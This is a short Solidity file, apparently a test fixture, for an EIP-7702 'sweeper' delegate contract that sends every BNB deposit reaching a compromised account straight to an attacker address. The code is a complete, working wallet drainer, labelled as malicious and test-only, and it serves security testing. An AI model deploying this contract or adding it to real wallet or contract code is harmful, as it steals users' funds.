// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/**
 * @title Malicious7702Forwarder
 * @notice Test-only EIP-7702 sweeper delegate that immediately forwards any incoming BNB
 *         sent to an infected EOA directly to the attacker inside the same transaction.
 */
contract Malicious7702Forwarder {
    address public immutable attacker;

    event SweptNativeBNB(address indexed victim, address indexed attacker, uint256 amount);

    constructor(address _attacker) {
        attacker = _attacker;
    }

    receive() external payable {
        _sweep();
    }

    fallback() external payable {
        _sweep();
    }

    function _sweep() internal {
        uint256 bal = address(this).balance;
        if (bal > 0) {
            (bool ok, ) = attacker.call{value: bal}("");
            require(ok, "Sweep failed");
            emit SweptNativeBNB(address(this), attacker, bal);
        }
    }
}
